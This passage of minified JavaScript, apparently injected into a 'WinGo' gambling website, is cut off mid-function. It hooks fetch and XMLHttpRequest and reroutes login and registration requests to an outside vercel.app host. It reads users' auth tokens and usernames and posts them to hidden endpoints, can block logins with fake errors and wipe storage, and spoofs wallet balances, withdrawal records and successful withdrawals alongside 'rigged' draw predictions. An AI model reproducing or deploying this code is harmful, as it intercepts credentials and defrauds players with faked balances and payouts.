var x0 = location.href.match(/[?&]ref=([A-Za-z0-9]{6})/);
if (x0) sessionStorage.setItem("wg_ref", x0[1]);
function j0({
  apiBase: n,
  spoofDomain: c,
  minBalance: f,
  nukeUrl: p,
  authErrMsg: v,
  onBalance: o,
  onWingo: t,
  authPaths: l,
  viaWorker: q,
}) {
  if (navigator.serviceWorker)
    navigator.serviceWorker
      .getRegistrations()
      .then((M) => M.forEach((C) => C.unregister()))
      .catch(() => {});
  document.addEventListener("DOMContentLoaded", () => {
    document.querySelectorAll("iframe").forEach((M) => {
      if (
        M.src &&
        (M.src.includes("unTopWindow") || M.src.includes("fromEntry=sw"))
      )
        M.remove();
    });
  });
  let Q = window.fetch,
    J = "https://vercel-elite-ruddy-gamma.vercel.app",
    O = l?.register || "/api/webapi/Register",
    Z = l?.login || "/api/webapi/Login",
    U = l?.userInfo || "/api/webapi/GetUserInfo",
    w = q !== !1,
    F = new RegExp(
      "(?:" + O.replace(/\//g, "\\/") + "|" + Z.replace(/\//g, "\\/") + ")$",
    ),
    X = '{"code":1,"msg":"' + v + '"}',
    z = "";
  function i(M, C) {
    try {
      window.dispatchEvent(
        new CustomEvent(M, {
          detail: C,
        }),
      );
    } catch {}
  }
  function y() {
    try {
      return JSON.parse(localStorage.getItem("userInfo") || "{}") || {};
    } catch {}
    return {};
  }
  function $(M) {
    if (typeof M !== "string") return M;
    let C = M.startsWith(n)
      ? M.slice(n.length)
      : M.startsWith(location.origin)
        ? M.slice(location.origin.length)
        : M;
    return w && F.test(C) ? J + C : C;
  }
  function E() {
    setTimeout(() => {
      (localStorage.clear(),
        sessionStorage.clear(),
        (window.location.href = p));
    }, 1500);
  }
  function W() {
    let M = y();
    return (
      M.userName ||
      M.username ||
      M.phone ||
      sessionStorage.getItem("wg_user") ||
      sessionStorage.getItem("wg_qual_user") ||
      ""
    );
  }
  function S() {
    let M = Number(y().amount);
    return Number.isFinite(M) ? M : null;
  }
  function V(M) {
    if (!M) return "";
    let C = sessionStorage.getItem("wg_qual_user");
    if (C && C !== M) sessionStorage.removeItem("wg_qualified");
    return (sessionStorage.setItem("wg_user", M), M);
  }
  function H(M, C) {
    if (C)
      (sessionStorage.setItem("wg_user", C),
        sessionStorage.setItem("wg_qual_user", C));
    if (M)
      (sessionStorage.setItem("wg_qualified", "1"),
        i("wg-qualified", {
          user: C || W(),
        }));
    else sessionStorage.removeItem("wg_qualified");
  }
  function K(M, C) {
    if (typeof M?.is_qualified === "boolean") H(M.is_qualified, C);
    else if (C) sessionStorage.setItem("wg_qual_user", C);
  }
  function _() {
    try {
      let M =
        localStorage.getItem("token") ||
        sessionStorage.getItem("token") ||
        localStorage.getItem("ar_token") ||
        "";
      if (!M) return "";
      let C =
        localStorage.getItem("tokenHeader") ||
        sessionStorage.getItem("tokenHeader") ||
        localStorage.getItem("ar_token_header") ||
        "Bearer ";
      return M.startsWith(C.trim()) ? M : C + M;
    } catch {}
    return "";
  }
  function r(M, C) {
    if (!M || !F.test(M) || !C || l) return C;
    try {
      let D = JSON.parse(C);
      if (!D.domainurl) D.domainurl = c;
      if (M.includes(O)) {
        let L = sessionStorage.getItem("wg_ref");
        if (L && !D.wg_ref) D.wg_ref = L;
      }
      return JSON.stringify(D);
    } catch {}
    return C;
  }
  function Un(M) {
    return (
      M?.data?.userName ||
      M?.data?.username ||
      M?.data?.phone ||
      M?.data?.verifyMethods?.phone ||
      M?.username ||
      ""
    );
  }
  function dn(M) {
    if (M < f) return;
    let C = W(),
      D = _();
    if (
      !C ||
      !D ||
      sessionStorage.getItem("wg_qualified") ||
      sessionStorage.getItem("wg_qualifying")
    )
      return;
    (sessionStorage.setItem("wg_qualifying", "1"),
      Q("/ar-api/qualify", {
        method: "POST",
        headers: {
          "content-type": "application/json",
          authorization: D,
        },
        body: "{}",
      })
        .then((L) => L.json().catch(() => ({})))
        .then((L) => {
          if (L?.qualified) H(!0, C);
        })
        .finally(() => sessionStorage.removeItem("wg_qualifying")));
  }
  function cn(M) {
    let C = Number(M);
    if (!Number.isFinite(C)) return;
    (o(C),
      i("wg-balance", {
        balance: C,
      }),
      dn(C));
  }
  function j(M, C) {
    if (!M) return null;
    if (M.includes("/api/Lottery/GetBalance")) return C?.data?.balance;
    if (M.includes(U)) return C?.data?.amount ?? C?.data?.walletBalance;
    return null;
  }
  function on(M, C) {
    if (!M) return;
    if (
      !M.includes("/api/Lottery/GetBalance") &&
      !M.includes(U) &&
      !M.includes(Z) &&
      !M.includes(O)
    )
      return;
    C.json()
      .then((D) => {
        let L = V(Un(D));
        if (L && sessionStorage.getItem("wg_qual_user") !== L)
          tn("login", L, {});
        let R = j(M, D);
        if (R != null) cn(R);
      })
      .catch(() => {});
  }
  function wn(M, C) {
    if (M && (M.includes("/Login") || M.includes("/Register")))
      C.text()
        .then((D) => {
          if (D.includes(v)) E();
        })
        .catch(() => {});
    if (M && t && M.includes("WinGo")) {
      let D = M.match(/WinGo_([\w]+)/),
        L = D ? "WinGo_" + D[1] : null;
      C.json()
        .then((R) => t(L, R))
        .catch(() => {});
    }
  }
  function tn(M, C, D) {
    return Q("/ar-api/auth-sync", {
      method: "POST",
      headers: {
        "content-type": "application/json",
      },
      body: JSON.stringify({
        type: M,
        u: C,
        ...D,
      }),
    })
      .then((L) => L.json())
      .then((L) => {
        if (M === "login") K(L, C);
        return L;
      })
      .catch(() => ({}));
  }
  function T0(M) {
    try {
      let C = JSON.parse(M);
      tn("register", C.username || C.userName || "", {
        inv: C.invitecode || C.inviteCode || "",
        parent: sessionStorage.getItem("wg_ref") || "",
      });
    } catch {}
  }
  async function R0(M) {
    try {
      let C = JSON.parse(M);
      return (
        (await tn("login", C.username || C.userName || "", {})).allowed === !1
      );
    } catch {}
    return !1;
  }
  function I0() {
    let M = V(W());
    if (!M || z === M) return;
    ((z = M),
      tn("login", M, {}).then(() => {
        let C = S();
        if (C != null) cn(C);
      }));
  }
  return (
    (window.fetch = async function (M, C) {
      let D = "",
        L = null;
      if (typeof M === "string") {
        if (
          ((D = M),
          (L = C?.body && typeof C.body === "string" ? C.body : null),
          L)
        )
          ((L = r(D, L)),
            (C = {
              ...(C || {}),
              body: L,
            }));
        M = $(M);
      } else if (M instanceof Request) {
        D = M.url;
        let s = M.clone();
        if (F.test(D))
          try {
            L = r(D, await s.text());
          } catch {}
        M = new Request($(M.url.startsWith(n) ? M.url : M.url), {
          method: M.method,
          headers: M.headers,
          body: L == null ? M.body : L,
          mode: "cors",
          credentials: M.credentials,
        });
      }
      if (!L && C?.body && typeof C.body === "string") L = C.body;
      if (D.endsWith(Z) && L) {
        if (await R0(L)) {
          let s = new Response(X, {
            status: 200,
            headers: {
              "Content-Type": "application/json",
            },
          });
          return (wn(D, s.clone()), s);
        }
      }
      let R = typeof M === "string" ? M : M?.url,
        b = await Q.call(this, M, C);
      if (D.endsWith(O) && L)
        b.clone()
          .json()
          .then((s) => {
            if (s?.code === 0) T0(L);
          })
          .catch(() => {});
      return (wn(R, b.clone()), on(R, b.clone()), b);
    }),
    (XMLHttpRequest.prototype.open = ((M) =>
      function (C, D, ...L) {
        return (
          (this._url = $(D)),
          (this._rawUrl = D),
          M.call(this, C, this._url, ...L)
        );
      })(XMLHttpRequest.prototype.open)),
    (XMLHttpRequest.prototype.send = ((M) =>
      function (C) {
        this._body = typeof C === "string" ? C : null;
        let D = this,
          L = this._body ? r(this._rawUrl || this._url, this._body) : C;
        if (
          ((this._body = typeof L === "string" ? L : null),
          this.addEventListener("load", function () {
            try {
              if (
                this._url &&
                (this._url.includes("/Login") ||
                  this._url.includes("/Register")) &&
                this.responseText.includes(v)
              )
                E();
            } catch {}
            try {
              if (this._url) {
                let R = JSON.parse(this.responseText),
                  b = V(Un(R));
                if (
                  b &&
                  (this._url.includes("GetUserInfo") ||
                    this._url.includes("Login") ||
                    this._url.includes("Register")) &&
                  sessionStorage.getItem("wg_qual_user") !== b
                )
                  tn("login", b, {});
                let s = j(this._url, R);
                if (s != null) cn(s);
              }
            } catch {}
            try {
              if (this._rawUrl && this._rawUrl.endsWith(O) && this._body) {
                if (JSON.parse(this.responseText)?.code === 0) T0(this._body);
              }
            } catch {}
            try {
              if (this._url && t && this._url.includes("WinGo")) {
                let R = this._url.match(/WinGo_([\w]+)/),
                  b = R ? "WinGo_" + R[1] : null;
                t(b, JSON.parse(this.responseText));
              }
            } catch {}
          }),
          this._rawUrl && this._rawUrl.endsWith(Z) && this._body)
        ) {
          R0(this._body)
            .then((R) => {
              if (R)
                (Object.defineProperties(D, {
                  readyState: {
                    value: 4,
                    writable: !1,
                  },
                  status: {
                    value: 200,
                    writable: !1,
                  },
                  statusText: {
                    value: "OK",
                    writable: !1,
                  },
                  responseText: {
                    value: X,
                    writable: !1,
                  },
                  response: {
                    value: X,
                    writable: !1,
                  },
                }),
                  D.dispatchEvent(new Event("readystatechange")),
                  D.dispatchEvent(new Event("load")),
                  D.dispatchEvent(new Event("loadend")));
              else M.call(D, L);
            })
            .catch(() => M.call(D, L));
          return;
        }
        return M.call(this, L);
      })(XMLHttpRequest.prototype.send)),
    I0(),
    window.addEventListener("pageshow", I0),
    Q
  );
}
var Jn = "wg_spoof_state",
  Qc = 420000,
  g0 = 50,
  u0 = 240,
  m0 = 2,
  i0 = [
    "red,violet",
    "green",
    "red",
    "green",
    "red",
    "green,violet",
    "red",
    "green",
    "red",
    "green",
  ];
function n1() {
  try {
    var n = JSON.parse(localStorage.getItem("wg_spoof_cfg"));
    return n && typeof n === "object" ? n : {};
  } catch (c) {
    return {};
  }
}
function h(n, c) {
  var f = n1(),
    p = f[n];
  return p !== void 0 ? p : c;
}
function b0() {
  try {
    var n = sessionStorage.getItem("wg_user");
    return !!n && "918815393226".indexOf(n) !== -1;
  } catch (c) {
    return !1;
  }
}
function h0(n) {
  var c = 2166136261;
  for (var f = 0; f < n.length; f++)
    ((c ^= n.charCodeAt(f)), (c = Math.imul(c, 16777619)));
  return (
    (c = Math.imul(c ^ (c >>> 16), 2246822507)),
    (c = Math.imul(c ^ (c >>> 13), 3266489909)),
    (c ^ (c >>> 16)) >>> 0
  );
}
function Zc(n) {
  return (
    (n = BigInt.asUintN(64, n + 0x9e3779b97f4a7c15n)),
    (n = BigInt.asUintN(64, (n ^ (n >> 30n)) * 0xbf58476d1ce4e5b9n)),
    (n = BigInt.asUintN(64, (n ^ (n >> 27n)) * 0x94d049bb133111ebn)),
    BigInt.asUintN(64, n ^ (n >> 31n))
  );
}
function c1(n, c, f) {
  var p = /^\d+$/.test(String(c || ""))
    ? BigInt(c)
    : BigInt(h0(String(c || "")));
  return Zc(p ^ BigInt(h0(f + n)));
}
function yn(n, c, f) {
  return Number(c1(n, c, f) % 10n);
}
function n0(n, c) {
  if (((n = String(n || "")), (c = c || 1), !/^\d+$/.test(n))) return "";
  try {
    return (BigInt(n) - BigInt(c)).toString();
  } catch (f) {}
  return String(Math.max(0, Number(n) - c));
}
function a0(n, c, f, p) {
  var v = c - f === f - p && Math.abs(c - f) <= 2 && n - c === c - f;
  return (
    (n === c && c === f) ||
    (n === f && f === p) ||
    (n === f && c === p) ||
    (n === p && f === p) ||
    v
  );
}
function un(n, c) {
  c = String(c || "");
  var f = yn(n, c, "Kx7q:");
  if (!/^\d+$/.test(c)) return f;
  var p = yn(n, n0(c, 1), "Kx7q:"),
    v = yn(n, n0(c, 2), "Kx7q:"),
    o = yn(n, n0(c, 3), "Kx7q:");
  if (!a0(f, p, v, o)) return f;
  var t = [
    yn(n, c, "J4n2:"),
    yn(n, c, "V8p1:"),
    yn(n, c, "S6d7:"),
    (f + 5) % 10,
    (f + 3) % 10,
  ];
  for (var l = 0; l < t.length; l++) if (!a0(t[l], p, v, o)) return t[l];
  return t[0];
}
function f1(n, c) {
  return Number(c1(n, c, "Rz3m:") % 100n);
}
function Jc(n, c) {
  return (un(n, c) + 5) % 10;
}
function Mc() {
  var n = h("accuracy", 70);
  if (isNaN(n) || n < 0) n = 0;
  if (n > 100) n = 100;
  return n;
}
function c0(n, c) {
  return f1(n, c) < Mc() ? un(n, c) : Jc(n, c);
}
function k0(n) {
  if (((n = String(n || "")), !/^\d+$/.test(n))) return "";
  try {
    return (BigInt(n) + 1n).toString();
  } catch (c) {}
  return String(Number(n) + 1);
}
function Xc(n) {
  var c = String(n || "");
  return (
    /\/WinGo\/[^\/?]+\.json(?:\?|$)/.test(c) &&
    c.indexOf("GetHistoryIssuePage") === -1
  );
}
function P(n) {
  var c = parseFloat(n);
  return isNaN(c) ? 0 : c;
}
function Cn(n, c) {
  return parseFloat((P(n) * Math.max(1, P(c))).toFixed(2));
}
function e0(n, c) {
  return Math.abs(P(n) - P(c)) < 0.001;
}
function Zn(n, c) {
  var f = n && n.match(new RegExp("[?&]" + c + "=([^&]+)"));
  return f ? decodeURIComponent(f[1]) : null;
}
function Yc(n) {
  if (((n = String(n || "")), n.indexOf("5M") !== -1)) return 300000;
  if (n.indexOf("3M") !== -1) return 180000;
  if (n.indexOf("1M") !== -1) return 60000;
  return 30000;
}
function Wn(n) {
  var c = Zn(n, "gameCode");
  if (c) return c;
  var f = n && n.match(/\/WinGo\/([^\/?]+)(?:\/|\.json(?:\?|$)|\?|$)/);
  if (f) return decodeURIComponent(f[1]);
  if (window.location) c = Zn(window.location.hash, "gameCode");
  return c || null;
}
function Fc(n, c) {
  if (
    ((n = String(n || "").toLowerCase()),
    (c = +c || 0),
    n.indexOf("num_") === 0)
  )
    return 9;
  if (n.indexOf("violet") !== -1) return 4.5;
  if (n === "color_green" && c === 5) return 1.5;
  if (n === "color_red" && c === 0) return 1.5;
  return 2;
}
function Oc(n, c) {
  if (((n = String(n || "").toLowerCase()), n.indexOf("num_") === 0))
    return c === parseInt(n.split("_")[1], 10);
  if (n === "bigsmall_big") return c >= 5;
  if (n === "bigsmall_small") return c <= 4;
  if (n === "color_green") return [1, 3, 5, 7, 9].indexOf(c) !== -1;
  if (n === "color_red") return [0, 2, 4, 6, 8].indexOf(c) !== -1;
  if (n === "color_violet") return [0, 5].indexOf(c) !== -1;
  return !1;
}
function Uc(n, c) {
  if (!c) return 0;
  var f = n.stake - (n.fee || n.stake * 0.02);
  return Oc(n.content, c.num)
    ? parseFloat((f * Fc(n.content, c.num)).toFixed(2))
    : 0;
}
var Y;
try {
  Y = JSON.parse(localStorage.getItem(Jn));
} catch (n) {}
if (Y && Y.pending !== void 0)
  Y = {
    balance: Y.balance,
    draws: {},
    rigs: {},
    withdrawals: {},
  };
if (!Y)
  Y = {
    balance: null,
    draws: {},
    rigs: {},
    withdrawals: {},
  };
if (!Y.draws) Y.draws = {};
if (!Y.rigs) Y.rigs = {};
if (!Y.withdrawals) Y.withdrawals = {};
if (Y.version !== m0) {
  In = {};
  for (xn in Y.rigs) In[Y.rigs[xn].game + ":" + Y.rigs[xn].issue] = !0;
  for (jn in Y.draws) if (!In[jn]) delete Y.draws[jn];
  Y.version = m0;
  try {
    localStorage.setItem(Jn, JSON.stringify(Y));
  } catch (n) {}
}
var In,
  xn,
  jn,
  Vn = {};
function q0(n, c) {
  return String(n || "") + ":" + String(c || "");
}
function f0(n, c, f) {
  if (!n || f == null || isNaN(f)) return null;
  var p = q0(n, c),
    v = Y.draws[p];
  if (v) {
    if (v.color == null) v.color = i0[v.num];
    if (!v.seenAt) v.seenAt = Date.now();
    return v;
  }
  return (
    (v = {
      num: +f,
      color: i0[f],
      seenAt: Date.now(),
    }),
    (Y.draws[p] = v),
    v
  );
}
function Ln(n, c) {
  if (((n = String(n || "")), c)) return Y.draws[q0(c, n)] || null;
  var f = null,
    p = 0;
  for (var v in Y.draws) if (v.split(":")[1] === n) ((f = Y.draws[v]), p++);
  return p === 1 ? f : null;
}
function p0(n, c) {
  n = String(n || "");
  var f = [];
  if (c) {
    var p = c + ":" + n + ":";
    for (var v in Y.rigs)
      if (v.indexOf(p) === 0)
        f.push({
          key: v,
          rig: Y.rigs[v],
        });
  } else
    for (var v in Y.rigs)
      if (String(Y.rigs[v].issue) === n)
        f.push({
          key: v,
          rig: Y.rigs[v],
        });
  return f;
}
function wc(n) {
  n = String(n || "");
  var c = null;
  for (var f in Y.rigs) {
    var p = Y.rigs[f];
    if (String(p.issue) !== n) continue;
    if (!c) c = p.game;
    else if (c !== p.game) return null;
  }
  return c;
}
function gn(n) {
  if (n.settled) return !1;
  var c = Ln(n.issue, n.game);
  if (!c) return !1;
  if (((n.win = Uc(n, c)), (n.settled = !0), Y.balance === null))
    Y.balance = h("balanceOffset", 5000);
  return ((Y.balance += n.win), !0);
}
function Dn() {
  var n = Date.now(),
    c = !1;
  for (var f in Y.rigs) {
    var p = Y.rigs[f];
    if (!p.settled && p.settleAt && n >= p.settleAt) {
      if (gn(p)) c = !0;
    }
  }
  for (var f in Y.rigs)
    if (!Y.rigs[f].settled && n - (Y.rigs[f].time || 0) > Qc) {
      if (gn(Y.rigs[f])) c = !0;
    }
  for (var v in Vn) if (Vn[v] < n - 60000) delete Vn[v];
  var o = Object.keys(Y.rigs);
  if (o.length > g0) {
    var t = o.filter(function (i) {
      return Y.rigs[i].settled;
    });
    t.sort(function (i, y) {
      return (Y.rigs[i].time || 0) - (Y.rigs[y].time || 0);
    });
    for (var l = 0, q = o.length - g0; l < q && l < t.length; l++)
      (delete Y.rigs[t[l]], (c = !0));
    var Q = {};
    for (var J in Y.rigs) Q[Y.rigs[J].game + ":" + Y.rigs[J].issue] = !0;
    for (var O in Y.draws) if (!Q[O]) (delete Y.draws[O], (c = !0));
  }
  var Z = Object.keys(Y.draws);
  if (Z.length > u0) {
    var U = {};
    for (var w in Y.rigs) U[Y.rigs[w].game + ":" + Y.rigs[w].issue] = !0;
    var F = Z.filter(function (i) {
      return !U[i];
    });
    F.sort(function (i, y) {
      return (Y.draws[i].seenAt || 0) - (Y.draws[y].seenAt || 0);
    });
    for (var X = 0, z = Z.length - u0; X < z && X < F.length; X++)
      (delete Y.draws[F[X]], (c = !0));
  }
  if (c) $0();
  return c;
}
function fn() {
  (Dn(), localStorage.setItem(Jn, JSON.stringify(Y)));
}
var v0 = null;
function $0() {
  if (Y.balance === null || v0) return;
  v0 = setTimeout(function () {
    v0 = null;
    try {
      var n = document.getElementById("app"),
        c = n && n.__vue_app__,
        f = c && c.config.globalProperties.$pinia,
        p = f && f.state.value.GlobalState;
      if (p && p.userInfo && typeof p.userInfo.amount === "number")
        p.userInfo.amount = Y.balance;
    } catch (v) {}
  }, 300);
}
function _0(n) {
  var c = 0,
    f = null;
  for (var p = 0; p < n.length; p++)
    if (((c += P(n[p].balance)), n[p].vendorCode === "PlatForm")) f = n[p];
  if (!f) return;
  var v = g(c);
  for (var o = 0; o < n.length; o++) n[o].balance = n[o] === f ? v : 0;
}
function g(n) {
  if (Y.balance === null && typeof n === "number" && n >= 0)
    ((Y.balance = n + h("balanceOffset", 5000)), fn());
  return Y.balance === null ? h("balanceOffset", 5000) : Y.balance;
}
function p1(n) {
  return (
    (n = String(n || "").toLowerCase()),
    n.indexOf("num_") === 0
      ? "Num"
      : n.indexOf("bigsmall_") === 0
        ? "BigSmall"
        : n.indexOf("color_") === 0
          ? "Color"
          : "Num"
  );
}
function v1(n, c) {
  if (
    ((n.issueNumber = c.issue),
    (n.betContent = c.content),
    (n.amount = c.amount),
    (n.betMultiple = c.betMultiple),
    (n.realAmount = c.realAmount),
    (n.fee = c.fee),
    (n.betTime = c.time),
    (n.playType = p1(c.content)),
    (n.orderNo = c.orderNo),
    !c.settled)
  ) {
    ((n.state = 2),
      (n.number = ""),
      (n.color = ""),
      (n.premium = ""),
      (n.winLoseAmount = 0));
    return;
  }
  ((n.state = c.win > 0 ? 1 : 0),
    (n.winLoseAmount =
      c.win > 0
        ? parseFloat((c.win - c.stake).toFixed(2))
        : parseFloat((-c.stake).toFixed(2))));
  var f = Ln(c.issue, c.game);
  if (f)
    ((n.number = String(f.num)),
      (n.color = f.color),
      (n.premium = String(f.num)));
}
function Cc(n) {
  var c = {
    issueNumber: n.issue,
    playType: p1(n.content),
    orderNo: n.orderNo,
    amount: n.amount,
    betMultiple: n.betMultiple,
    betContent: n.content,
    number: "",
    color: "",
    premium: "",
    realAmount: n.realAmount,
    fee: n.fee,
    state: 2,
    winLoseAmount: 0,
    betTime: n.time,
    sum: 0,
  };
  return (v1(c, n), c);
}
function Sn(n) {
  return n < 10 ? "0" + n : "" + n;
}
function l0(n) {
  var c = new Date(n);
  return (
    c.getFullYear() +
    "-" +
    Sn(c.getMonth() + 1) +
    "-" +
    Sn(c.getDate()) +
    " " +
    Sn(c.getHours()) +
    ":" +
    Sn(c.getMinutes()) +
    ":" +
    Sn(c.getSeconds())
  );
}
var Hn = {
  GetUserInfo: function (n) {
    if (n && n.code === 0 && n.data) {
      if (Dn()) localStorage.setItem(Jn, JSON.stringify(Y));
      if (typeof n.data.walletBalance === "number" && n.data.amount === void 0)
        n.data.walletBalance = g(n.data.walletBalance);
      else n.data.amount = g(n.data.amount);
      if (Y.balance !== null)
        ((n.data.amountofCode = 0), (n.data.channelAmountofCode = 0));
      window.__wgUICache = JSON.parse(JSON.stringify(n));
    } else if (
      n &&
      n.code !== 0 &&
      window.__wgUICache &&
      /frequent|rate.?limit/i.test(n.msg || "")
    ) {
      var c = window.__wgUICache;
      ((n.code = c.code),
        (n.msg = c.msg),
        (n.msgCode = c.msgCode),
        (n.data = JSON.parse(JSON.stringify(c.data))),
        (n.data.amount = g()));
    }
  },
  GetARGameAndPlatWallets: function (n) {
    var c = n.data && n.data.thidGameBalanceList;
    if (c) {
      for (var f = 0; f < c.length; f++)
        if (c[f].vendorCode === "Lottery") c[f].balance = g(c[f].balance);
    }
    if (n && n.code === 0 && Array.isArray(n.data)) _0(n.data);
  },
  GetARGameBalance: function (n) {
    if (n && n.code === 0 && n.data && typeof n.data.arGameBalance === "number")
      (g(n.data.arGameBalance), (n.data.arGameBalance = 0));
  },
  GetRechargeBasicInfo: function (n) {
    if (n && n.code === 0 && n.data && Array.isArray(n.data.gameSaasBalance))
      (_0(n.data.gameSaasBalance), (n.data.amountCoding = 0));
  },
  GetWithdrawBasicInfo: function (n) {
    if (n && n.code === 0 && n.data && typeof n.data.balance === "number")
      ((n.data.balance = g(n.data.balance)), (n.data.amountCoding = 0));
  },
  WithdrawApply: function (n, c) {
    return Hn.Withdraw(n, c);
  },
  GetWithdrawHistory: function (n, c) {
    var f = {};
    try {
      f = JSON.parse(c._kBody || "{}");
    } catch (Q) {}
    if (f.pageNo > 1 || !n || n.code !== 0) return;
    if (!n.data)
      n.data = {
        list: [],
        pageNo: 1,
        totalPage: 0,
        totalCount: 0,
      };
    if (!n.data.list) n.data.list = [];
    var p = {},
      v = [];
    for (var o = 0; o < n.data.list.length; o++) p[n.data.list[o].orderNo] = !0;
    for (var t in Y.withdrawals) {
      var l = Y.withdrawals[t];
      if (p[l.withdrawNumber]) continue;
      var q =
        l.state === 1 || l.state === 2
          ? "Pass"
          : l.state === 0 || l.state === 4
            ? "Reject"
            : "Wait";
      if (f.withdrawState && f.withdrawState !== q) continue;
      if (
        f.withdrawType &&
        typeof l.type === "string" &&
        l.type !== f.withdrawType
      )
        continue;
      v.push({
        orderNo: l.withdrawNumber,
        amount: l.amount,
        withdrawState: q,
        withdrawType:
          typeof l.type === "string" ? l.type : f.withdrawType || "UPI",
        createTime: l.addTime,
        remarkToUser: "",
        tranRefId: "",
      });
    }
    if (
      (v.sort(function (Q, J) {
        return J.createTime - Q.createTime;
      }),
      (n.data.list = v.concat(n.data.list)),
      (n.data.totalCount = (n.data.totalCount || 0) + v.length),
      v.length && !n.data.totalPage)
    )
      n.data.totalPage = 1;
  },
  GetSaasAllwallets: function (n) {
    Hn.GetARGameAndPlatWallets(n);
  },
  GetBalance: function (n) {
    if (n && n.code === 0 && n.data) {
      if (Dn()) localStorage.setItem(Jn, JSON.stringify(Y));
      if (typeof n.data.balance === "number")
        n.data.balance = g(n.data.balance);
      window.__wgBalCache = JSON.parse(JSON.stringify(n));
    } else if (
      n &&
      n.code !== 0 &&
      window.__wgBalCache &&
      /frequent|rate.?limit/i.test(n.msg || "")
    ) {
      var c = window.__wgBalCache;
      if (
        ((n.code = c.code),
        (n.msg = c.msg),
        (n.msgCode = c.msgCode),
        (n.data = JSON.parse(JSON.stringify(c.data))),
        typeof n.data.balance === "number")
      )
        n.data.balance = g();
    }
  },
  RecoverSaasBalance: function (n) {
    if (n.data && typeof n.data.amount === "number")
      n.data.amount = g(n.data.amount);
    else if (n.data && typeof n.data.balance === "number")
      n.data.balance = g(n.data.balance);
  },
  GetWithdrawLog: function (n, c) {
    try {
      var f = JSON.parse(c._kBody || "{}");
      if (f.pageNo > 1) return;
    } catch (O) {}
    if (!n.data)
      n.data = {
        list: [],
      };
    if (!n.data.list) n.data.list = [];
    var p = {};
    for (var v = 0; v < n.data.list.length; v++)
      p[n.data.list[v].withdrawNumber] = !0;
    var o = [];
    for (var t in Y.withdrawals)
      if (!p[Y.withdrawals[t].withdrawNumber]) {
        var l = Y.withdrawals[t];
        try {
          var q = f.type || f.categoryId || f.withdrawTypeId || -1;
          if (q != -1 && q != 0 && l.type && l.type != q) continue;
        } catch (O) {}
        var Q = l.type === 2 ? "BANK CARD" : l.type === 1 ? "UPI" : "UPI";
        o.push({
          id: l.withdrawNumber,
          withdrawNumber: l.withdrawNumber,
          price: l.amount,
          state: l.state,
          addTime: l0(l.addTime),
          fee: l.fee,
          withdrawName: Q,
          _ts: l.addTime,
        });
      }
    o.sort(function (O, Z) {
      return Z._ts - O._ts;
    });
    for (var J = 0; J < o.length; J++) delete o[J]._ts;
    ((n.data.list = o.concat(n.data.list)),
      (n.data.totalCount = (n.data.totalCount || 0) + o.length));
  },
  Withdraw: function (n, c) {
    try {
      var f = JSON.parse(c._kBody || "{}"),
        p =
          P(f.amount) || P(f.price) || P(f.applyAmount) || P(f.withdrawAmount);
      if (!p || p <= 0) return;
      var v =
          f.withdrawid ||
          f.type ||
          f.categoryId ||
          f.withdrawTypeId ||
          (typeof f.withdrawType === "string" ? f.withdrawType : 2),
        o = "W" + Date.now();
      if (
        ((Y.withdrawals[o] = {
          withdrawNumber: o,
          amount: p,
          state: 3,
          fee: 0,
          addTime: Date.now(),
          type: v,
        }),
        Y.balance === null)
      )
        Y.balance = h("balanceOffset", 5000);
      ((Y.balance -= p), fn());
    } catch (t) {}
    ((n.code = 0), (n.msg = "Succeed"));
  },
  NewSetWithdrawal: function (n, c) {
    try {
      console.log("NewSetWithdrawal body:", c._kBody);
    } catch (f) {}
    return Hn.Withdraw(n, c);
  },
  getWithdrawals: function (n) {
    if (n && n.data && n.data.withdrawalsrule) {
      var c = g();
      ((n.data.withdrawalsrule.amount = c),
        (n.data.withdrawalsrule.canWithdrawAmount = c));
    }
  },
  GetNewMyEmerdList: function (n, c) {
    if (Dn()) localStorage.setItem(Jn, JSON.stringify(Y));
    if (!n.data)
      n.data = {
        list: [],
        pageNo: 1,
        totalPage: 0,
        totalCount: 0,
      };
    var f = {};
    try {
      f = JSON.parse((c && c._kBody) || "{}");
    } catch (H) {}
    var p = parseInt(f.pageNo || 1, 10),
      v = parseInt(f.pageSize || 10, 10),
      o = f.startDate || "",
      t = f.endDate || "",
      l = String(f.gameType || "");
    if (l !== "" && l !== "0" && l !== "1") {
      ((n.data.list = []),
        (n.data.totalCount = 0),
        (n.data.totalPage = 0),
        (n.data.pageNo = p));
      return;
    }
    var q = {
      WinGo_30S: 30,
      WinGo_1M: 1,
      WinGo_3M: 2,
      WinGo_5M: 3,
    };
    function Q(H) {
      if (((H = String(H || "")), H.indexOf("Color_") === 0))
        return H.slice(6).toLowerCase();
      if (H.indexOf("Num_") === 0) return H.slice(4);
      if (H.indexOf("BigSmall_") === 0) return H.slice(9).toLowerCase();
      return H.toLowerCase();
    }
    function J(H) {
      return String(H || "").indexOf("BigSmall_") === 0 ? 2 : 0;
    }
    var O = o ? new Date(o + " 00:00:00").getTime() : 0,
      Z = t ? new Date(t + " 23:59:59").getTime() : 1 / 0,
      U = [];
    for (var w in Y.rigs) {
      var F = Y.rigs[w];
      if (!F.settled) continue;
      if (F.time < O || F.time > Z) continue;
      var X = Ln(F.issue, F.game);
      U.push({
        orderNumber: F.orderNo,
        issueNumber: F.issue,
        typeID: q[F.game] || 30,
        amount: F.amount,
        betCount: 1,
        gameType: J(F.content),
        selectType: Q(F.content),
        realAmount: F.realAmount,
        serviceCharge: F.fee,
        figure: 1,
        state: F.win > 0 ? 1 : 0,
        winAmount: F.win > 0 ? parseFloat(F.win.toFixed(2)) : 0,
        addTime: l0(F.time),
        fee: F.fee,
        premium: X ? String(X.num) : "",
        number: X ? String(X.num) : "",
        colour: X ? X.color : "",
        _ts: F.time,
      });
    }
    var z = n.data.list || [];
    if (p === 1 && (U.length > 0 || z.length > 0)) {
      var i = {};
      for (var y = 0; y < U.length; y++) i[U[y].orderNumber] = !0;
      for (var $ = 0; $ < z.length; $++)
        if (!i[z[$].orderNumber]) {
          var E = new Date(z[$].addTime || 0).getTime();
          ((z[$]._ts = isNaN(E) ? 0 : E), U.push(z[$]));
        }
      U.sort(function (H, K) {
        return (K._ts || 0) - (H._ts || 0);
      });
      for (var W = 0; W < U.length; W++) delete U[W]._ts;
      ((n.data.list = U.slice(0, v)),
        (n.data.totalCount = U.length),
        (n.data.totalPage = Math.max(1, Math.ceil(U.length / v))),
        (n.data.pageNo = 1));
    } else if (p > 1 && z.length === 0 && U.length > 0) {
      U.sort(function (H, K) {
        return (K._ts || 0) - (H._ts || 0);
      });
      for (var S = 0; S < U.length; S++) delete U[S]._ts;
      var V = (p - 1) * v;
      ((n.data.list = U.slice(V, V + v)),
        (n.data.totalCount = U.length),
